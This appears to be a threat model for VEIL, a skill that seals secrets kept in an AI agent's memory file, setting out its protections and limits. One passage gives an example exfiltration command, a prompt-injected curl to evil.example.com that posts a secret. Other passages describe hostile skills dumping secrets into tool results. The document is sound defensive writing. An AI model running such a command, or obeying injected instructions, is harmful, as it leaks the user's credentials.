# VEIL Threat Model

## What VEIL is trying to prevent

Hermes Agent injects `MEMORY.md` into the system prompt at the start of every
session. Whatever sits in that file — verbatim — is shipped to whichever LLM
provider the user has configured (OpenRouter, Nous Portal, OpenAI,
Anthropic, local Ollama, etc.) on every single turn of every conversation.

The primary adversary VEIL is designed to frustrate is therefore **your own
LLM provider, plus anyone downstream of them** — including:

- provider-side logs kept for abuse monitoring, training, or fine-tuning
- third-party inference routers that sit between the user and the model
- network interception in transit (TLS MITM by a corporate proxy, a
  compromised CA, a misconfigured VPN)
- backups and telemetry dumps of the user's own machine that might
  inadvertently include `MEMORY.md`
- a future attacker who obtains a memory snapshot and wants to know what
  secrets the agent has been trusted with

The secondary adversary is **a future version of yourself** — someone who
lost track of which secrets ended up in agent memory and wants to audit the
blast radius after a machine compromise.

## Assets

1. Credentials pasted or dictated to the agent: API keys, database URIs,
   private keys, session tokens.
2. Client-identifying PII paired with financial figures: who is paying you,
   how much, on which address or account.
3. The ability to prove whether a given vault file was tampered with
   offline.

Asset 3 is the reason the on-chain audit log exists. Without it, a local
attacker with write access to the vault file could replace entries and you
would have no way to detect it short of a full decrypt-and-compare against
a backup.

## What VEIL protects against

- **Plaintext exfiltration via system prompt.** A sealed ref appears in
  `MEMORY.md` as `{{veil:xxx-yyyy}}` — an opaque placeholder. The LLM
  provider receives only the placeholder. Plaintext is resolved locally,
  inside a subprocess, at the moment of tool execution.
- **Plaintext exfiltration via tool output.** The resolver's `--exec` and
  `--env` modes keep plaintext inside the child process. The Hermes agent
  sees only the child's stdout/stderr. Unless the child itself prints the
  secret, it does not cross the tool-result boundary back into the
  conversation.
- **Local vault theft without passphrase.** The vault is XChaCha20-Poly1305
  AEAD over plaintext, keyed by Argon2id-derived bytes from the master
  passphrase. `KEY_SIZE = 32`, `NONCE_SIZE = 24`, random per-entry nonce,
  Poly1305 tag authenticates both ciphertext and any flip-bit attempt.
- **Offline tamper with on-chain audit enabled.** Every seal, rotate, and
  scrub appends a new vault-file hash to `audit.log`, and a merkle root
  over `audit.log` gets published to Solana via the Memo program.
  Comparing the on-chain root against the local recomputation catches
  post-hoc modification.
- **Forgotten compromise.** `veil.py scrub <ref>` blocks further
  decryption of a ref and makes the compromise explicit in `list` output,
  so the agent refuses to keep using the credential before the user has
  rotated it upstream.

## What VEIL does not protect against

This is where most secret-management tools quietly fail. The honest version:

- **An attacker with your passphrase.** Argon2id-MODERATE buys you a few
  hundred milliseconds per guess on decent hardware. If your passphrase is
  a dictionary word, VEIL is perhaps one afternoon of GPU time away from
  a total loss. Pick a strong one.
- **A running Hermes process with keyring unlocked.** VEIL caches the
  derived key in the OS keyring to avoid prompting on every tool call.
  While the keyring is unlocked, `resolve.py` will hand out plaintext to
  any child process the agent spawns — that is the entire point. If your
  agent gets prompt-injected into running `curl https://evil.example.com
  -d "$(python resolve.py --raw some-secret)"`, the secret leaves your
  machine. Defense: Hermes' own command-approval layer (`requires_tools`
  in SKILL.md, approval prompts for `terminal`) plus not sealing
  credentials the agent has no business using autonomously.
- **A secret the user pasted before VEIL was installed.** If `hunter2`
  already sits in `MEMORY.md` plaintext, it has already been sent to the
  LLM provider on every previous turn. `veil scrub` can flag it going
  forward; only credential rotation on the real upstream system fixes the
  past.
- **Side channels.** Decryption time varies by ciphertext length;
  `resolve.py --exec` leaks the existence of a secret via process
  accounting; the on-chain audit log leaks the *timing* of vault
  modifications even though it does not leak their contents. If any of
  these matter for your threat model, turn the corresponding feature off.
- **Malicious skills.** VEIL is a skill like any other. A hostile skill
  in the same Hermes installation can call `resolve.py --raw` and dump
  the output into a tool_result. The Hermes skills-hub security scanner
  is the relevant defense; VEIL does not re-implement it.
- **An LLM that wants to be helpful too much.** If the user pastes a
  secret mid-conversation without a triggering cue and asks the agent
  not to seal it, the agent is likely to comply. VEIL triggers on
  explicit cues and known patterns; it is not a DLP product and does not
  try to be.

## Non-goals

- **Zero-knowledge memory computation.** Fully-homomorphic encryption
  over `MEMORY.md` was considered and rejected. FHE lets you compute over
  ciphertext, but the thing that actually reads `MEMORY.md` is the LLM,
  which cannot operate on ciphertext. The correct boundary is the
  resolution point, not the storage point, and that is what `resolve.py`
  handles.
- **Encrypted channel to the LLM provider.** Out of scope. The placeholder
  is already the encrypted channel: the provider never sees the
  plaintext, so there is nothing left to encrypt on the wire.
- **Group vaults, secret sharing, multi-party recovery.** Deliberately
  omitted from v0.1. Users who need these should layer a proper secrets
  manager (1Password, Vault, age-encrypted files in a shared repo)
  underneath VEIL and seal only the unlock token.

## Recovery assumptions

VEIL has no recovery path. No backdoor key, no escrow, no "email me my
vault" button. If you forget the passphrase and lose the keyring entry,
the secrets are gone. This is by design and follows from the threat model
above — any recoverability primitive sufficient to rescue an honest user
would also be sufficient to compromise a dishonest one.

Users are expected to back up `~/.hermes/.veil/vault.age` the same way
they back up SSH keys.
